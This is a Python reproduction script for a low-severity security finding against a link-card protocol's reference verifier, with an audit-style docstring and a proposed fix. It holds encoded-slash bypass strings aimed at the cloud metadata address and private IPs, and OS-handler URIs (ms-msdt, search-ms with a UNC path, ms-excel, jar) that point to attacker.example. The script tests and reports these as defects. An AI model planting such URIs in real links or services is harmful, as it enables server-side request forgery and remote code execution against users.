"""S1-H15 -- opaque / unknown-scheme LocatorUri: encoded-delimiter bypass of the private-host rule, and OS-handler schemes.

Class:    I (LOW) for (a) -- the reference's own draft.28 opaque private-host filter is bypassed by a
          percent-encoded '/' after the host or a percent-encoded single-label authority;
          II (LOW) for (b) -- the registry's scheme *denylist* admits dangerous OS URI handlers in
          user-clicked `seallink-card/1` links, and SPEC-01 gives no host-extraction algorithm for
          opaque URIs, so clean-room implementations cannot agree on (a).
Severity: LOW (unknown schemes are never auto-fetched by verifiers; impact is limited to clients /
          OS handlers that understand the scheme, or users clicking card links)

Claim
-----
(a) SPEC-01:203 (draft.28): "Apply the registry's private host restrictions to opaque schemes as
well."  The reference splits the opaque part on a literal '/' / '?' *before* percent-decoding, then
tests the decoded remainder.  `custom:169.254.169.254/latest`, `custom:localhost`,
`custom://localhost/` are refused `WIRE_STRING`, but `custom:169.254.169.254%2flatest`,
`custom:10.0.0.5%2Fadmin`, `custom:localhost%2f`, `custom:metadata%2f` pass the full wire pipeline
(Step 8 schema + Step 9b.2) inside a card avatar locator or link.  (Transport endpoints are not
affected: `_validate_transport_endpoint` rejects any '%' in the authority candidate; a
percent-encoded authority such as `custom://%6cocalhost/` passes `validate_locator_uri` alone but is
stopped earlier by the `LocatorUri` schema pattern, which forbids '%' in authorities.)
(b) `registry/locator-schemes.json` `forbidden_schemes` is a denylist (javascript, data, file, ...);
`ms-msdt:`, `search-ms:` (with an encoded UNC path), `ms-officecmd:`, `ms-excel:ofv%7Cu%7C...` and
`jar:http://...!/` pass the full wire pipeline in human-clicked card links.

Spec anchors
------------
* spec/SPEC-01-wire-and-crypto.md:203 ("Apply the registry's private host restrictions to opaque
  schemes as well."; encoded-slash rule stated only "For authority paths").
* spec/SPEC-01-wire-and-crypto.md:241 (opaque `<scheme>:<opaque>` syntax; no host algorithm).
* registry/locator-schemes.json `forbidden_schemes`, `syntax_invariants.display_only_exception`,
  `$comment` ("unrecognized future schemes pass wire validation").

Code anchors
------------
* tools/seallink_ref.py:6009-6029 `safe_opaque_address` (partition on raw '/' then `unquote`; the
  bare-IP regex no longer matches `169.254.169.254/`).
* tools/seallink_verifier.py:3317-3333 (Card avatar/links -> `_validate_locator_uri_step9b`).

Proposed minimal fix
--------------------
In `validate_locator_uri`/`safe_opaque_address` reject `%2f`, `%3f`, `%23`, `%5c`, `%40`, `%3a`
(either case) in the opaque part and in authorities of unknown schemes, or percent-decode first
and then split; specify the opaque host-extraction algorithm normatively; switch user-clicked
`links[]` to an allowlist (https, mailto, nostr, seallink, ...).
"""
from __future__ import annotations

import copy
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

ID = "S1-H15"


def base_card() -> dict:
    data = json.loads((ROOT / "vectors" / "security-conformance-01-wire-identity-origin.json").read_text("utf-8"))
    for case in data["cases"]:
        if case["id"] == "d13-c2-card-avatar-and-links-admit":
            return copy.deepcopy(case["inputs"]["object"])
    raise SystemExit("base vector missing")


def check(v: sv.Tier1Verifier, where: str, uri: str):
    card = base_card()
    if where == "link":
        card["links"] = [{"label": "x", "url": uri}]
    else:
        card["avatar"]["locators"] = [uri]
    return v.verify_wire_bytes(sl.jcs_encode(card))


def main() -> int:
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    ok = True
    base_ok = v.verify_wire_bytes(sl.jcs_encode(base_card()))[0]
    print(f"[control] unmodified card vector admits: {base_ok}")
    ok &= base_ok is True
    pairs = [  # (bypass, literal control)
        ("custom:169.254.169.254%2flatest", "custom:169.254.169.254/latest"),
        ("custom:10.0.0.5%2Fadmin", "custom:10.0.0.5/admin"),
        ("custom:localhost%2f", "custom:localhost"),
        ("custom:metadata%2f", "custom:metadata"),
    ]
    for where in ("avatar", "link"):
        for bad, ctrl in pairs:
            rb, rc = check(v, where, bad), check(v, where, ctrl)
            print(f"[defect] {where:6s} {bad:34s} -> {rb[0] and 'ADMIT' or rb[1]:12s} | [control] {ctrl:30s} -> {rc[0] and 'ADMIT' or rc[1]}")
            ok &= rb[0] is True and rc == (False, "WIRE_STRING")
    handlers = ["ms-msdt:id%20PCWDiagnostic%20/skip%20force", "search-ms:query=x&crumb=location:%5C%5Cattacker.example%5Cshare",
                "ms-officecmd:LaunchOfficeAppForResult", "ms-excel:ofv%7Cu%7Chttps://attacker.example/x.xlsx",
                "jar:http://attacker.example/x.jar!/"]
    for uri in handlers:
        r = check(v, "link", uri)
        print(f"[defect] link   {uri:62s} -> {r[0] and 'ADMIT' or r[1]}")
        ok &= r[0] is True
    for uri in ("javascript:alert(1)", "vbscript:msgbox", "gopher://attacker.example/x"):
        r = check(v, "link", uri)
        print(f"[control] link  {uri:62s} -> {r[0] and 'ADMIT' or r[1]}")
        ok &= r == (False, "WIRE_STRING")
    if ok:
        print(f"RESULT: CONFIRMED {ID}")
        return 0
    print(f"RESULT: NOT-REPRODUCED {ID}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
